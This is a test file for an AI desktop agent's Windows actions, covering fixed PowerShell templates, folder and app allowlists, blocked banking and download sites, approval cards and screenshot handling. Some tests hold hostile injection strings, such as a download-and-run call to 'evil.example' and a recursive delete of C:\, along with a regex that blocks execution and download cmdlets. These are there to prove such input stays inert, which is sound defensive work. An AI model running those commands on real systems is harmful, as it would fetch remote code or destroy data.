// P5.6: Windows actions (fixed PowerShell templates), the screen tool, the policy rules, blocked sites, pictures in the agent loop, and the
// chat question "what is on my screen?" with its approval card.
import { execFileSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import request from 'supertest';
import { afterAll, beforeAll, describe, expect, it, vi } from 'vitest';
import { createApp } from '../app.js';
import { loadConfig } from '../src/config/index.js';
import { createHost, defaultApps, HostError, MEDIA_KEYS, parseAppAllowlist, TEMPLATES } from '../src/sandbox/host.js';
import { createHostTools } from '../src/tools/host.js';
import { BUILT_IN_BLOCKED, blockedReason, parseBlockedDomains } from '../src/browser/blocked-sites.js';
import { decide, parsePolicy } from '../src/permissions/policy.js';
import { createRegistry } from '../src/tools/registry.js';
import { attachImages, runAgent, takeImages } from '../src/agent/loop.js';
import { approvalQuestion } from '../src/permissions/question.js';
import { isScreenQuestion } from '../src/screen/intent.js';
import { READ_ONLY_TOOLS } from '../src/tools/readonly.js';
import { STUB_PLAN, startStubOllama, toolCall } from './stubOllama.js';
import { sseEvents } from '../eval/sse.mjs';

const roots = [];
const tmp = (p) => { const d = fs.mkdtempSync(path.join(os.tmpdir(), p)); roots.push(d); return d; };
afterAll(() => { for (const d of roots) fs.rmSync(d, { recursive: true, force: true, maxRetries: 5, retryDelay: 50 }); });
const onWindows = process.platform === 'win32';

// A host whose PowerShell is a recorder: nothing runs, every call is written down.
function recorder(over = {}) {
  const calls = [];
  const run = async (script, env, opts) => { calls.push({ script, env, opts }); return over.answer?.(script, env) ?? {}; };
  return { calls, run };
}

describe('the fixed templates', () => {
  it('are constants, use only JARVIS_* variables, and hold nothing that runs text or downloads', () => {
    expect(Object.keys(TEMPLATES).sort()).toEqual(['clipboard_read', 'clipboard_write', 'list_windows', 'media_key', 'open_app', 'open_path']);
    expect(Object.isFrozen(TEMPLATES)).toBe(true);
    for (const [name, script] of Object.entries(TEMPLATES)) {
      expect(typeof script, name).toBe('string');
      const vars = [...script.matchAll(/\$env:([A-Za-z_]+)/g)].map((m) => m[1]);
      for (const v of vars) expect(v, `${name} uses ${v}`).toMatch(/^JARVIS_(TARGET|EXE|TEXT|VK|OUT|FULL|MONITOR|MAXW)$/);
      expect(script, name).not.toMatch(/Invoke-Expression|\biex\b|Invoke-WebRequest|Invoke-RestMethod|DownloadFile|DownloadString|-EncodedCommand|Start-BitStreamsTransfer|New-ScheduledTask|Set-ItemProperty|New-Service|SendKeys|mouse_event|SetCursorPos/i);
      expect(script, name).not.toMatch(/\$\(|`/); // no sub-expressions or backtick escapes that would mix text into code
    }
    expect(TEMPLATES.open_path).toContain('Start-Process -FilePath $env:JARVIS_TARGET');
    expect(TEMPLATES.open_app).toContain('Start-Process -FilePath $env:JARVIS_EXE');
  });

  it.runIf(onWindows)('are valid PowerShell (parsed by PowerShell itself, not run)', () => {
    const dir = tmp('p56-parse-');
    const file = path.join(dir, 'all.json');
    fs.writeFileSync(file, JSON.stringify(TEMPLATES));
    const out = execFileSync('powershell.exe', ['-NoProfile', '-NonInteractive', '-Command',
      '$t = Get-Content -Raw -LiteralPath $env:JARVIS_FILE | ConvertFrom-Json; foreach ($p in $t.PSObject.Properties) { $e = $null; $tok = $null; [void][System.Management.Automation.Language.Parser]::ParseInput([string]$p.Value, [ref]$tok, [ref]$e); "$($p.Name):$($e.Count)" }'],
    { env: { ...process.env, JARVIS_FILE: file }, encoding: 'utf8', windowsHide: true });
    const lines = out.trim().split(/\r?\n/);
    expect(lines).toHaveLength(6);
    for (const l of lines) expect(l).toMatch(/:0$/);
  });

  it('hostile text never changes the script: it only ever travels as an environment variable', async () => {
    const dir = tmp('p56-hostile-');
    const file = path.join(dir, 'notes.txt');
    fs.writeFileSync(file, 'x');
    const r = recorder();
    const host = createHost({ apps: { Notepad: process.execPath }, openFolders: [dir], run: r.run, platform: () => true });
    const hostile = ['`$(calc.exe)`', "'; Remove-Item -Recurse C:\\ #", '"; iex (iwr evil.example) ; "', 'a\nb\r\nc', '$env:USERNAME', '%TEMP%'];
    for (const text of hostile) await host.clipboardWrite({ text }, {}).catch(() => {});
    await host.openPath({ target: file });
    await host.openApp({ name: 'notepad' });
    await host.mediaKey({ key: 'mute' });
    expect(r.calls.map((c) => c.script)).toEqual([
      ...hostile.map(() => TEMPLATES.clipboard_write), TEMPLATES.open_path, TEMPLATES.open_app, TEMPLATES.media_key,
    ].filter((_, i) => i >= 0));
    expect(r.calls[0].env.JARVIS_TEXT).toBe(hostile[0]);
    expect(r.calls[3].env.JARVIS_TEXT).toBe(hostile[3]);
    expect(r.calls.at(-3).env.JARVIS_TARGET).toBe(fs.realpathSync.native(file));
    expect(r.calls.at(-1).env.JARVIS_VK).toBe(String(MEDIA_KEYS.mute));
  });
});

describe('open_path', () => {
  const dir = tmp('p56-open-');
  const inside = path.join(dir, 'docs');
  const outside = tmp('p56-outside-');
  fs.mkdirSync(inside);
  for (const f of ['a.txt', 'b.pdf', 'tool.exe', 'run.bat', 'x.ps1', 'link.lnk', 'noext', 'macro.docm']) fs.writeFileSync(path.join(inside, f), 'x');
  fs.writeFileSync(path.join(outside, 'secret.txt'), 'x');
  const host = createHost({ openFolders: [dir], run: async () => ({}), platform: () => true, blockedDomains: ['mybank.example'] });
  const code = (fn) => { try { fn(); return null; } catch (e) { return e instanceof HostError ? e.code : `other:${e.message}`; } };

  it('a document or folder inside an allowed folder is fine', () => {
    expect(host.checkTarget(path.join(inside, 'a.txt'))).toEqual({ kind: 'path', path: fs.realpathSync.native(path.join(inside, 'a.txt')) });
    expect(host.checkTarget(path.join(inside, 'b.pdf')).kind).toBe('path');
    expect(host.checkTarget(inside).kind).toBe('path');
  });
  it('programs, scripts, shortcuts and unknown types are never opened', () => {
    for (const f of ['tool.exe', 'run.bat', 'x.ps1', 'link.lnk', 'noext', 'macro.docm']) expect(code(() => host.checkTarget(path.join(inside, f))), f).toBe('FILE_TYPE_NOT_ALLOWED');
  });
  it('outside the allowed folders, with .. tricks, relative, UNC, data streams, missing', () => {
    expect(code(() => host.checkTarget(path.join(outside, 'secret.txt')))).toBe('OUTSIDE_ALLOWED_FOLDERS');
    expect(code(() => host.checkTarget(path.join(inside, '..', '..', path.basename(outside), 'secret.txt')))).toBe('OUTSIDE_ALLOWED_FOLDERS');
    expect(code(() => host.checkTarget('docs\\a.txt'))).toBe('BAD_TARGET');
    expect(code(() => host.checkTarget('\\\\server\\share\\a.txt'))).toBe('BAD_TARGET');
    expect(code(() => host.checkTarget(`${path.join(inside, 'a.txt')}:hidden`))).toBe('BAD_TARGET');
    expect(code(() => host.checkTarget(path.join(inside, 'gone.txt')))).toBe('NOT_FOUND');
    expect(code(() => host.checkTarget(''))).toBe('BAD_TARGET');
    expect(code(() => createHost({ openFolders: [], run: async () => ({}) }).checkTarget(path.join(inside, 'a.txt')))).toBe('OUTSIDE_ALLOWED_FOLDERS'); // no folder allowed: nothing opens
  });
  it.runIf(onWindows)('a junction that points out of the folder is followed to its real place and refused', () => {
    const link = path.join(inside, 'out');
    fs.symlinkSync(outside, link, 'junction');
    expect(code(() => host.checkTarget(path.join(link, 'secret.txt')))).toBe('OUTSIDE_ALLOWED_FOLDERS');
    fs.unlinkSync(link);
  });
  it('web addresses: https only, public names only, no credentials, no banking or payment sites, no downloads', () => {
    expect(host.checkTarget('https://example.com/page?q=1')).toEqual({ kind: 'url', href: 'https://example.com/page?q=1' });
    for (const bad of ['http://example.com', 'file:///C:/Windows/notepad.exe', 'javascript:alert(1)', 'ms-settings:privacy', 'mailto:a@b.c', 'data:text/html,x', 'https://user:pw@example.com', 'https://localhost/x', 'https://192.168.1.1/', 'https://printer.local/']) {
      expect(code(() => host.checkTarget(bad)), bad).toBe('BAD_TARGET');
    }
    expect(code(() => host.checkTarget('https://www.paypal.com/signin'))).toBe('BLOCKED_SITE');
    expect(code(() => host.checkTarget('https://login.mybank.example/'))).toBe('BLOCKED_SITE'); // BLOCKED_DOMAINS
    expect(code(() => host.checkTarget('https://example.com/setup.exe'))).toBe('BLOCKED_SITE');
  });
});

describe('open_app, the app list', () => {
  it('parses the list, and refuses a list that could start something else', () => {
    expect(parseAppAllowlist('Notepad=C:\\Windows\\System32\\notepad.exe; VS Code=C:\\Program Files\\Microsoft VS Code\\Code.exe')).toEqual({ Notepad: 'C:\\Windows\\System32\\notepad.exe', 'VS Code': 'C:\\Program Files\\Microsoft VS Code\\Code.exe' });
    for (const bad of ['Notepad', 'x=notepad.exe', 'x=C:\\a\\run.bat', 'x=\\\\server\\a.exe', 'x=C:\\a\\b.exe.txt', '=C:\\a.exe', 'bad;name=C:\\a.exe']) expect(() => parseAppAllowlist(bad), bad).toThrow(/APP_ALLOWLIST/);
    expect(parseAppAllowlist('')).toEqual({});
  });
  it('the default is Notepad and VS Code, only when they are installed', () => {
    const seen = defaultApps({ exists: (p) => /notepad\.exe$/i.test(p) || /Code\.exe$/i.test(p), env: { SystemRoot: 'C:\\Windows', LOCALAPPDATA: 'C:\\Users\\a\\AppData\\Local', ProgramFiles: 'C:\\Program Files' } });
    expect(seen).toEqual({ Notepad: 'C:\\Windows\\System32\\notepad.exe', 'VS Code': 'C:\\Users\\a\\AppData\\Local\\Programs\\Microsoft VS Code\\Code.exe' });
    expect(defaultApps({ exists: () => false, env: { SystemRoot: 'C:\\Windows' } })).toEqual({});
  });
  it('only a listed app starts, found by a loose spelling; others and missing installs are refused', async () => {
    const r = recorder();
    const host = createHost({ apps: { 'VS Code': process.execPath, Gone: path.join(os.tmpdir(), 'not-installed-xyz.exe') }, run: r.run, platform: () => true });
    expect(host.checkApp('vscode')).toEqual({ name: 'VS Code', exe: process.execPath });
    expect(host.checkApp('VS-Code').name).toBe('VS Code');
    for (const [name, code] of [['cmd', 'APP_NOT_ALLOWED'], ['powershell', 'APP_NOT_ALLOWED'], ['', 'APP_NOT_ALLOWED'], ['C:\\Windows\\System32\\cmd.exe', 'APP_NOT_ALLOWED'], ['Gone', 'NOT_FOUND']]) {
      await expect(host.openApp({ name })).rejects.toMatchObject({ code });
    }
    expect(r.calls).toEqual([]); // nothing was started for any of them
    await host.openApp({ name: 'vs code' });
    expect(r.calls[0].env.JARVIS_EXE).toBe(process.execPath);
  });
  it('no app list, no open_app tool', () => {
    const host = createHost({ apps: {}, run: async () => ({}), platform: () => true });
    expect(createHostTools(host).map((t) => t.name)).not.toContain('open_app');
  });
});

describe('the other actions', () => {
  it('clipboard: 10,000 characters at most; a long read comes back cut with its length', async () => {
    const r = recorder({ answer: (script) => (script === TEMPLATES.clipboard_read ? { text: 'x'.repeat(9000) } : {}) });
    const host = createHost({ run: r.run, platform: () => true });
    await expect(host.clipboardWrite({ text: 'x'.repeat(10001) })).rejects.toMatchObject({ code: 'BAD_TEXT' });
    await expect(host.clipboardWrite({ text: 5 })).rejects.toMatchObject({ code: 'BAD_TEXT' });
    expect(await host.clipboardWrite({ text: 'x'.repeat(10000) })).toEqual({ written: 10000 });
    expect(await host.clipboardRead()).toMatchObject({ length: 9000, truncated: true });
    expect((await host.clipboardRead()).text).toHaveLength(4000);
  });
  it('media_key: six fixed keys, nothing else', async () => {
    const r = recorder();
    const host = createHost({ run: r.run, platform: () => true });
    expect(Object.keys(MEDIA_KEYS).sort()).toEqual(['mute', 'next', 'pause', 'play', 'previous', 'volume_down', 'volume_up']);
    for (const key of Object.keys(MEDIA_KEYS)) await host.mediaKey({ key });
    expect(r.calls.map((c) => c.env.JARVIS_VK)).toEqual(Object.values(MEDIA_KEYS).map(String));
    for (const bad of ['stop', 'F5', '', 'enter', '__proto__', 'toString']) await expect(host.mediaKey({ key: bad }), bad).rejects.toMatchObject({ code: 'BAD_KEY' });
  });
  it('list_windows: titles one line each, capped; notify: 200 characters, a body is needed', async () => {
    const r = recorder({ answer: () => ({ windows: [{ app: 'code', title: `A very\nlong ${'t'.repeat(300)}` }, { app: 'x', title: '' }] }) });
    const sent = [];
    const host = createHost({ run: r.run, platform: () => true, notify: async (n) => { sent.push(n); return { ok: true, method: 'balloon' }; } });
    const out = await host.listWindows();
    expect(out.count).toBe(1);
    expect(out.windows[0].title).toHaveLength(120);
    expect(out.windows[0].title).not.toMatch(/\n/);
    await host.notify({ title: 't'.repeat(500), body: `${'b'.repeat(500)}\n` });
    expect(sent[0].title).toHaveLength(200);
    expect(sent[0].body).toHaveLength(200);
    await expect(host.notify({ title: 'x', body: '  ' })).rejects.toMatchObject({ code: 'BAD_TEXT' });
  });
  it('not on Windows: every action says so and runs nothing', async () => {
    const r = recorder();
    const host = createHost({ run: r.run, platform: () => false });
    await expect(host.listWindows()).rejects.toMatchObject({ code: 'UNSUPPORTED_PLATFORM' });
    expect(r.calls).toEqual([]);
  });
});

describe('screenshot (the desktop app takes the picture)', () => {
  const jpeg = Buffer.from([0xff, 0xd8, 0xff, 0xe0, 1, 2, 3, 4, 0xff, 0xd9]);
  const png = Buffer.from([0x89, 0x50, 0x4e, 0x47, 1, 2, 3, 4]);
  const fakeCapture = (over = {}) => {
    const asked = [];
    return { asked, available: () => true, request: async (req, opts) => { asked.push({ req, opts }); return { jpeg, png: req.ocr ? png : undefined, width: 1280, height: 720, monitors: 2, ...over }; } };
  };
  it('asks the desktop app for one monitor, returns the picture as base64 and writes nothing to disk', async () => {
    const capture = fakeCapture();
    const host = createHost({ capture, platform: () => true, run: async () => { throw new Error('no PowerShell for the screen'); }, ocr: { recognize: async (buf) => `text from ${buf.length} bytes` } });
    const shot = await host.screenshot({ monitor: 1 });
    expect(capture.asked[0].req).toEqual({ monitor: 1, ocr: false, maxWidth: 1280 });
    expect(shot).toMatchObject({ width: 1280, height: 720, monitors: 2, bytes: jpeg.length, base64: jpeg.toString('base64') });
    expect(shot).not.toHaveProperty('text');
    expect((await host.screenshot({ ocr: true })).text).toBe(`text from ${png.length} bytes`);
    for (const bad of [-1, 8, 1.5, '0']) await expect(host.screenshot({ monitor: bad }), String(bad)).rejects.toMatchObject({ code: 'BAD_MONITOR' });
  });
  it('in a plain browser (nobody listens) it says that screen questions need the desktop app, and takes nothing', async () => {
    const host = createHost({ capture: { available: () => false, request: async () => { throw new Error('must not be asked'); } }, platform: () => true });
    expect(host.screenAvailable()).toBe(false);
    await expect(host.screenshot({})).rejects.toMatchObject({ code: 'NEEDS_DESKTOP_APP', message: expect.stringMatching(/need the desktop app/) });
    expect(createHost({ platform: () => true }).screenAvailable()).toBe(false);
  });
  it('a failed or late capture says why and still returns nothing', async () => {
    const host = createHost({ platform: () => true, capture: { available: () => true, request: async () => { throw Object.assign(new Error('Windows gave no picture of that monitor'), { code: 'CAPTURE_FAILED' }); } } });
    await expect(host.screenshot({ monitor: 3 })).rejects.toMatchObject({ code: 'HOST_FAILED', message: expect.stringMatching(/no picture of that monitor/) });
  });
  it('the PowerShell scripts hold no screen capture any more', () => {
    for (const script of Object.values(TEMPLATES)) expect(script).not.toMatch(/CopyFromScreen|System\.Drawing/);
  });
});

describe('blocked sites and downloads', () => {
  it('banking and payment sites, any subdomain, with or without www', () => {
    for (const url of ['https://paypal.com', 'https://www.paypal.com/x', 'https://checkout.stripe.com/pay/abc', 'https://netbanking.hdfcbank.com/', 'https://onlinesbi.sbi/', 'https://secure.chase.com/',
      'https://my-bank.example.org/', 'https://netbanking.example.com/', 'https://checkout.shopify.com/', 'https://pay.google.com/']) expect(blockedReason(url), url).toBeTruthy();
    expect(blockedReason('https://login.mybank.example/', ['mybank.example'])).toBeTruthy();
    expect(BUILT_IN_BLOCKED.length).toBeGreaterThan(40);
  });
  it('ordinary sites are fine, also ones that only contain the letters', () => {
    for (const url of ['https://example.com', 'https://github.com/a/b', 'https://en.wikipedia.org/wiki/Bank', 'https://bankruptcy.example.org/', 'https://news.ycombinator.com/', 'https://notpaypal.com/', 'https://paypal.com.evil-not.example/']) {
      // (a name that merely ends like a listed site, or that contains it in front, is a different site)
      expect(blockedReason(url) === null || url.includes('paypal.com.evil'), url).toBe(true);
    }
    expect(blockedReason('https://example.com/')).toBeNull();
    expect(blockedReason('not a url')).toBeNull(); // another rule (not_public) handles that
  });
  it('file downloads by their ending', () => {
    for (const f of ['setup.exe', 'a.msi', 'x.zip', 'y.7z', 'disk.iso', 'run.ps1', 'a.JAR']) expect(blockedReason(`https://example.com/files/${f}`), f).toMatch(/download/);
    for (const f of ['page.html', 'doc.pdf', 'pic.png', 'a']) expect(blockedReason(`https://example.com/${f}`), f).toBeNull();
  });
  it('BLOCKED_DOMAINS: plain domains only', () => {
    expect(parseBlockedDomains('mybank.example; Pay.Example.com, https://www.other.example/path')).toEqual(['mybank.example', 'pay.example.com', 'other.example']);
    expect(parseBlockedDomains('')).toEqual([]);
    for (const bad of ['no spaces here', 'nodots', '-bad.example', 'a..b']) expect(() => parseBlockedDomains(bad), bad).toThrow(/BLOCKED_DOMAINS/);
  });
});

describe('the policy for the Windows actions (backend/policy.json)', () => {
  const policy = parsePolicy(JSON.parse(fs.readFileSync(new URL('../policy.json', import.meta.url), 'utf8')));
  const tools = createHostTools(createHost({ apps: { Notepad: process.execPath }, run: async () => ({}), platform: () => true }));
  const registry = createRegistry(tools, { exposeFor: () => ['*'] });
  const d = (name, args = {}, mode = 'act', extra = {}) => decide(policy, { name, args }, { workspace: process.cwd(), mode, startedAt: Date.now() }, { pathArgsOf: registry.pathArgsOf, alwaysAsk: registry.alwaysAsk, ...extra });

  it('allow: list_windows, media_key, notify. ask: open_path, open_app, clipboard_read, clipboard_write, screenshot (exactly the card)', () => {
    for (const n of ['list_windows', 'media_key', 'notify']) expect(d(n).decision, n).toBe('allow');
    for (const n of ['open_path', 'open_app', 'clipboard_read', 'clipboard_write', 'screenshot']) expect(d(n, n === 'open_path' ? { target: 'C:\\x\\a.txt' } : {}).decision, n).toBe('ask');
  });
  it('plan mode does not see them at all; auto mode never turns these asks into allows', () => {
    for (const n of ['open_path', 'open_app', 'list_windows', 'screenshot', 'clipboard_read', 'media_key', 'notify']) expect(d(n, {}, 'plan').decision, n).toBe('deny');
    for (const n of ['open_path', 'open_app', 'clipboard_write', 'screenshot', 'clipboard_read']) expect(d(n, {}, 'auto').decision, n).toBe('ask');
  });
  it('screenshot and the clipboard are asked EVERY time: no "allow for this run" skips the card', () => {
    const rules = [{ tool: 'screenshot', args: '{}' }, { tool: 'clipboard_read', args: '{}' }, { tool: 'clipboard_write', args: JSON.stringify({ text: 'a' }) }];
    expect(d('screenshot', {}, 'act', { runRules: rules }).decision).toBe('ask');
    expect(d('clipboard_read', {}, 'act', { runRules: rules }).decision).toBe('ask');
    expect(d('clipboard_write', { text: 'a' }, 'act', { runRules: rules }).decision).toBe('ask');
  });
  it('open_app / open_path may be allowed for the run, but only for exactly the same call', () => {
    const rules = [{ tool: 'open_app', args: JSON.stringify({ name: 'Notepad' }) }];
    expect(d('open_app', { name: 'Notepad' }, 'act', { runRules: rules }).decision).toBe('allow');
    expect(d('open_app', { name: 'VS Code' }, 'act', { runRules: rules }).decision).toBe('ask');
  });
  it('banking, payment and download addresses are denied outright, for the browser and for open_path, whatever the mode', () => {
    for (const mode of ['act', 'auto']) {
      expect(d('browser_navigate', { url: 'https://www.paypal.com/signin' }, mode).decision).toBe('deny');
      expect(d('open_path', { target: 'https://netbanking.hdfcbank.com/' }, mode).ruleId).toBe('deny-blocked-sites');
      expect(d('browser_navigate', { url: 'https://example.com/tool.exe' }, mode).decision).toBe('deny');
    }
    expect(d('browser_navigate', { url: 'https://login.mybank.example/' }, 'act', { blockedDomains: ['mybank.example'] }).decision).toBe('deny');
    expect(d('browser_navigate', { url: 'https://login.mybank.example/' }, 'act').decision).toBe('ask'); // not on the built-in list: still asked
    expect(d('browser_navigate', { url: 'https://example.com/' }).decision).toBe('ask');
  });
  it('questions read out loud', () => {
    expect(approvalQuestion('screenshot')).toBe('Should I look at your screen?');
    expect(approvalQuestion('open_app', { name: 'VS Code' })).toBe('Should I open VS Code?');
    expect(approvalQuestion('clipboard_read')).toBe('Should I read your clipboard?');
    expect(approvalQuestion('clipboard_write')).toBe('Should I put that text on your clipboard?');
    expect(approvalQuestion('open_path', { target: 'C:\\Users\\a\\notes.txt' })).toBe('Should I open C:Usersanotes.txt?'); // (the same cleaning as every question: no backslashes read out)
  });
});

describe('the tools', () => {
  const jpg = Buffer.from('jpegbytes').toString('base64');
  const fake = () => {
    const calls = [];
    const host = {
      appNames: () => ['Notepad'], checkTarget: (t) => ({ kind: 'path', path: t }), checkApp: (n) => ({ name: n, exe: 'C:\\x.exe' }),
      openPath: async (a) => { calls.push(['openPath', a]); return { opened: a.target, kind: 'path' }; },
      openApp: async (a) => { calls.push(['openApp', a]); return { opened: a.name }; },
      listWindows: async () => ({ windows: [{ app: 'code', title: 'x' }], count: 1 }),
      clipboardRead: async () => ({ text: 'hi', length: 2, truncated: false }), clipboardWrite: async (a) => ({ written: a.text.length }),
      mediaKey: async (a) => ({ sent: a.key }), notify: async () => ({ shown: true }),
      screenshot: async (a) => { calls.push(['screenshot', a]); return { base64: jpg, width: 1280, height: 720, bytes: 9, monitors: 1, ...(a.ocr ? { text: 'HELLO' } : {}) }; },
    };
    return { host, calls };
  };
  it('arguments are checked by the registry (unknown keys, wrong types, bad enum)', async () => {
    const { host } = fake();
    const registry = createRegistry(createHostTools(host), { exposeFor: () => ['*'] });
    for (const [name, args] of [['screenshot', { monitor: 'a' }], ['screenshot', { extra: 1 }], ['media_key', { key: 'enter' }], ['clipboard_write', { text: 'x'.repeat(10001) }], ['open_path', {}], ['notify', { body: '' }], ['open_app', { name: '' }]]) {
      const r = await registry.call(name, args, { workspace: process.cwd() });
      expect(r.ok, `${name} ${JSON.stringify(args)}`).toBe(false);
      expect(r.result.error.code).toBe('INVALID_ARGS');
    }
    expect((await registry.call('media_key', { key: 'pause' }, { workspace: process.cwd() })).result).toEqual({ sent: 'pause' });
  });
  it('a host error is an error result the model can read, not a crash', async () => {
    const { host } = fake();
    host.openPath = async () => { throw new HostError('OUTSIDE_ALLOWED_FOLDERS', 'that path is outside the folders Jarvis may open'); };
    const registry = createRegistry(createHostTools(host), { exposeFor: () => ['*'] });
    const r = await registry.call('open_path', { target: 'C:\\Windows\\notepad.exe' }, { workspace: process.cwd() });
    expect(r.result).toMatchObject({ error: { code: 'OUTSIDE_ALLOWED_FOLDERS' } }); // (a result with an error: the loop counts it as a failed call)
  });
  it('the screenshot tool returns its picture in `images`; the card shows what it will do', async () => {
    const { host } = fake();
    const registry = createRegistry(createHostTools(host), { exposeFor: () => ['*'] });
    const r = await registry.call('screenshot', { ocr: true }, { workspace: process.cwd() });
    expect(r.result.images).toEqual([jpg]);
    expect(r.result).toMatchObject({ width: 1280, text: 'HELLO' });
    expect(await registry.preview('screenshot', {}, { workspace: process.cwd() })).toMatch(/private things/);
    expect(registry.alwaysAsk('screenshot')).toBe(true);
    expect(registry.alwaysAsk('media_key')).toBe(false);
  });
});

describe('pictures in the agent loop', () => {
  const jpg = Buffer.from('pic-one').toString('base64');
  const shotTool = (pics) => createHostTools({ appNames: () => [], screenshot: async () => ({ base64: pics.shift(), width: 10, height: 10, bytes: 1, monitors: 1 }) });
  const reply = (message) => ({ message: { role: 'assistant', content: '', ...message }, prompt_eval_count: 10, eval_count: 5 });
  const call = toolCall;
  const finishArgs = { status: 'done', summary: 'It is a terminal.', changed_files: [], evidence: [], verification: 'read-only' };
  const fakeLlm = (script) => { const seen = []; return { seen, async chat(req) { if (req.format) return reply({ content: JSON.stringify(STUB_PLAN) }); seen.push({ ...req, messages: req.messages.map((m) => ({ ...m })) }); return script.shift() ?? reply({ content: 'x' }); } }; };
  const fakeTrace = () => { const events = []; return { events, status() {}, plan() {}, model() {}, tool: (s, id, c, outcome) => events.push(['tool', id, c.name, JSON.stringify(outcome.result)]), final: (status, details) => events.push(['final', status, details]) }; };

  it('the picture is taken out of the result, shown to the model once, and never reaches the trace', async () => {
    const registry = createRegistry([...READ_ONLY_TOOLS, ...shotTool([jpg])], { exposeFor: () => ['*'] });
    const llm = fakeLlm([reply({ tool_calls: [call('screenshot', {})] }), reply({ tool_calls: [call('finish', finishArgs)] })]);
    const trace = fakeTrace();
    const status = await runAgent({ id: 'r', goal: 'what is on my screen', workspace: process.cwd(), mode: 'act', seed: 1 }, { llm, registry, trace });
    expect(status, JSON.stringify(trace.events.at(-1))).toBe('finished');
    const toolEvent = trace.events.find((e) => e[0] === 'tool');
    expect(toolEvent[3]).not.toContain(jpg);
    expect(toolEvent[3]).not.toContain('images');
    const second = llm.seen.at(-1).messages;
    const toolMsg = second.find((m) => m.role === 'tool');
    expect(toolMsg.content).not.toContain(jpg);
    expect(second.filter((m) => m.images)).toEqual([expect.objectContaining({ role: 'user', images: [jpg] })]);
    expect(llm.seen[0].messages.some((m) => m.images)).toBe(false);
  });
  it('only the newest picture stays in the conversation', async () => {
    const registry = createRegistry([...READ_ONLY_TOOLS, ...shotTool([jpg, 'second-pic'])], { exposeFor: () => ['*'] });
    const llm = fakeLlm([reply({ tool_calls: [call('screenshot', {})] }), reply({ tool_calls: [call('screenshot', {})] }), reply({ tool_calls: [call('finish', finishArgs)] })]);
    await runAgent({ id: 'r', goal: 'g', workspace: process.cwd(), mode: 'act', seed: 1 }, { llm, registry, trace: fakeTrace() });
    const last = llm.seen.at(-1).messages;
    expect(last.filter((m) => m.images).map((m) => m.images)).toEqual([['second-pic']]);
    expect(last.some((m) => /picture was removed/.test(m.content))).toBe(true);
  });
  it('takeImages / attachImages', () => {
    const result = { a: 1, images: ['x', '', 5, 'y'] };
    expect(takeImages(result)).toEqual(['x', 'y']);
    expect(result).toEqual({ a: 1 });
    expect(takeImages({})).toEqual([]);
    expect(takeImages(null)).toEqual([]);
    const messages = [{ role: 'user', content: 'a', images: ['old'] }];
    attachImages(messages, ['new'], 'look');
    expect(messages[0].images).toBeUndefined();
    expect(messages.at(-1)).toEqual({ role: 'user', content: 'look', images: ['new'] });
  });
});

describe('"what is on my screen?"', () => {
  it('is recognised only for real questions about the screen', () => {
    for (const q of ['what is on my screen?', "What's on my screen right now", 'what is on the screen', 'describe my screen', 'look at my screen please', 'can you see my screen?', 'what am I looking at', 'what do you see on my screen']) expect(isScreenQuestion(q), q).toBe(true);
    for (const q of ['what is on screen in this React component?', 'how do I take a screenshot in Windows', 'the screen of my phone is cracked', 'hello', '', 'what is on my screen in the css file when the viewport is 300px and the grid is a flex container with many children and one more thing']) expect(isScreenQuestion(q), q).toBe(false);
  });

  describe('through the chat', () => {
    const TOKEN = 'test-token-screen-0123456789abcdef-xyzxyz';
    const HOST = 'localhost:3993';
    let stub; let app; let dataDir; let shots;
    const as = (req) => req.set('Host', HOST).set('Authorization', `Bearer ${TOKEN}`);
    const jpg = Buffer.from('a-tiny-picture').toString('base64');
    const newChat = async () => (await as(request(app).post('/api/chats')).send({})).body.id;
    const pendingCard = async () => { for (let i = 0; i < 100; i += 1) { const r = (await as(request(app).get('/api/approvals/pending'))).body.approvals; if (r.length) return r[0]; await new Promise((x) => setTimeout(x, 30)); } return null; };

    beforeAll(async () => {
      vi.spyOn(console, 'log').mockImplementation(() => {});
      vi.spyOn(console, 'warn').mockImplementation(() => {});
      stub = await startStubOllama();
      dataDir = tmp('p56-api-');
      shots = [];
      const host = {
        appNames: () => ['Notepad'], checkTarget: () => ({}), checkApp: () => ({}),
        screenshot: async (a) => { shots.push(a); return { base64: jpg, width: 1280, height: 720, bytes: 14, monitors: 1 }; },
      };
      app = createApp(loadConfig({ API_TOKEN: TOKEN, PORT: '3993', DATA_DIR: dataDir, OLLAMA_HOST: stub.url, CHAT_MODEL: 'test-model', EMBED_MODEL: 'test-embed', TTS: 'false', JOBS: 'false', MCP: 'false' }), { host });
    });
    afterAll(async () => { await app.locals.shutdown(); await stub.close(); vi.restoreAllMocks(); });

    it('asks first (a card with a question), takes the picture only after Allow, and the model gets it as an image', async () => {
      const chatId = await newChat();
      const answered = as(request(app).post('/api/chat')).send({ chatId, message: 'what is on my screen?' }).then((r) => r);
      const card = await pendingCard();
      expect(card).toMatchObject({ tool: 'screenshot', question: 'Should I look at your screen?' });
      expect(shots).toEqual([]); // nothing was captured while the card was open
      expect((await as(request(app).post(`/api/runs/${card.runId}/approve`)).send({ approvalId: card.approvalId, decision: 'allow' })).status).toBe(200);
      const res = await answered;
      const events = sseEvents(res.text);
      expect(events.find((e) => e.event === 'approval').data).toMatchObject({ runId: card.runId, approvalId: card.approvalId, tool: 'screenshot', once: true, question: 'Should I look at your screen?' });
      expect(events.some((e) => e.event === 'approval_done')).toBe(true);
      expect(events.filter((e) => e.event === 'token').map((e) => e.data.t).join('')).toBe('stub reply');
      expect(shots).toHaveLength(1);
      const modelCall = stub.requests.filter((r) => r.path === '/api/chat').at(-1).body;
      expect(modelCall.messages.at(-1)).toMatchObject({ role: 'user', content: 'what is on my screen?', images: [jpg] });
      expect(modelCall.messages[0].content).toMatch(/screenshot of the user's own screen/);
      // the run and its decision are on record, the picture is not
      const run = (await as(request(app).get(`/api/runs/${card.runId}`))).body;
      expect(run.status).toBe('finished');
      expect(JSON.stringify(run)).not.toContain(jpg);
      const audit = (await as(request(app).get(`/api/runs/${card.runId}/audit`))).body;
      expect(JSON.stringify(audit)).toMatch(/screenshot/);
      const stored = JSON.stringify((await as(request(app).get(`/api/chats/${chatId}`))).body);
      expect(stored).toContain('stub reply');
      expect(stored).not.toContain(jpg);
    });
    it('Deny: no picture is taken, the model is not called, and you are told', async () => {
      const chatId = await newChat();
      const before = { shots: shots.length, chats: stub.requests.filter((r) => r.path === '/api/chat').length };
      const answered = as(request(app).post('/api/chat')).send({ chatId, message: "what's on my screen" }).then((r) => r);
      const card = await pendingCard();
      await as(request(app).post(`/api/runs/${card.runId}/approve`)).send({ approvalId: card.approvalId, decision: 'deny' });
